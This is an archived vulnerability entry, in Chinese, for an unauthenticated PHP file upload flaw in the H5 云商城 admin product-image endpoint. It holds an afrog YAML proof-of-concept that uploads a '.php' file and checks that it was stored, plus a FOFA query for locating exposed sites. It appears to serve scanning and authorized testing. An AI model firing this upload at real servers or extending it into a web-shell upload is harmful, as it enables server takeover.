---
title: 'h5-yun-commodtiy-uploadfile: H5 云商城 file.php 文件上传'
cve: ''
severity: 高危
type: ''
vendor: ''
product: h5-yun-commodtiy-uploadfile
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/h5-yun-commodtiy-uploadfile.yaml
biupoc_url: https://poc.biu.life/ti/clr8EpgQ0tv7pG52wlCJVsuqT2GuUi-9P4uh46saddY9VFSvQEkYEcz2dqR0sqVS4oTViiXouDlcHrTRyeI6mlhyd-tO_lqT5B-745XKKZC5jFYzz5kL
references:
- https://cn-sec.com/archives/2726250.html
- https://www.ddpoc.com/DVB-2024-7083.html
- https://github.com/Kelichen1113/POC-EXP
- https://blog.csdn.net/weixin_45790890/article/details/141462885
- https://blog.csdn.net/nnn2188185/article/details/141468488
- https://github.com/LaoW1823/POC-EXP
---

# h5-yun-commodtiy-uploadfile: H5 云商城 file.php 文件上传

> 数据来源：[BiuPoC](https://poc.biu.life/ti/clr8EpgQ0tv7pG52wlCJVsuqT2GuUi-9P4uh46saddY9VFSvQEkYEcz2dqR0sqVS4oTViiXouDlcHrTRyeI6mlhyd-tO_lqT5B-745XKKZC5jFYzz5kL) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：h5-yun-commodtiy-uploadfile
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

由于H5 云商城 /admin/commodtiy 接口商品图片上传处，没有对用户传入的文件进行校验和过滤判断，导致未经身份验证的远程攻击者可直接上传恶意后门文件，执行恶意代码，获取服务器权限。fofa: body="/public/qbsp.php""

## PoC

```yaml
id: h5-yun-commodtiy-uploadfile

info:
  name: H5 云商城 file.php 文件上传
  author: Superhero
  severity: critical
  description: |-
    由于H5 云商城 /admin/commodtiy 接口商品图片上传处，没有对用户传入的文件进行校验和过滤判断，导致未经身份验证的远程攻击者可直接上传恶意后门文件，执行恶意代码，获取服务器权限。
    fofa: body="/public/qbsp.php""
  tags: fileupload
  created: 2024/05/31

set:
  randstr: randomLowercase(10)
  randbody: randomLowercase(30)
  rboundary: randomLowercase(8)
rules:
  r0:
    request:
      method: POST
      path: /admin/commodtiy/file.php?upload=1
      headers:
        Content-Type: multipart/form-data; boundary=----WebKitFormBoundary{{rboundary}}
      body: "\
        ------WebKitFormBoundary{{rboundary}}\r\n\
        Content-Disposition: form-data; name=\"file\"; filename=\"{{randstr}}.php\"\r\n\
        Content-Type: application/octet-stream\r\n\
        \r\n\
        {{randbody}}\r\n\
        ------WebKitFormBoundary{{rboundary}}--\r\n\
        "
    expression: response.status == 200 && response.body.bcontains(b'/admin') && response.body.bcontains(b'/commodtiy')  && response.body.bcontains(b'/upload')
    output:
      search: '"(?P<uploadfile>[0-9]+\\.php)\"".bsubmatch(response.body)'
      uploadfile: search["uploadfile"]
  r1:
    request:
      method: GET
      path: /admin/commodtiy/upload/{{uploadfile}}
    expression: response.status == 200 && response.body.bcontains(bytes(randbody))
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_h5-yun-commodtiy-uploadfile-h5-云商城-file-php-文件上传.yaml`](../../pocs/2025/2025_h5-yun-commodtiy-uploadfile-h5-云商城-file-php-文件上传.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/h5-yun-commodtiy-uploadfile.yaml
- https://cn-sec.com/archives/2726250.html
- https://www.ddpoc.com/DVB-2024-7083.html
- https://github.com/Kelichen1113/POC-EXP
- https://blog.csdn.net/weixin_45790890/article/details/141462885
- https://blog.csdn.net/nnn2188185/article/details/141468488
- https://github.com/LaoW1823/POC-EXP
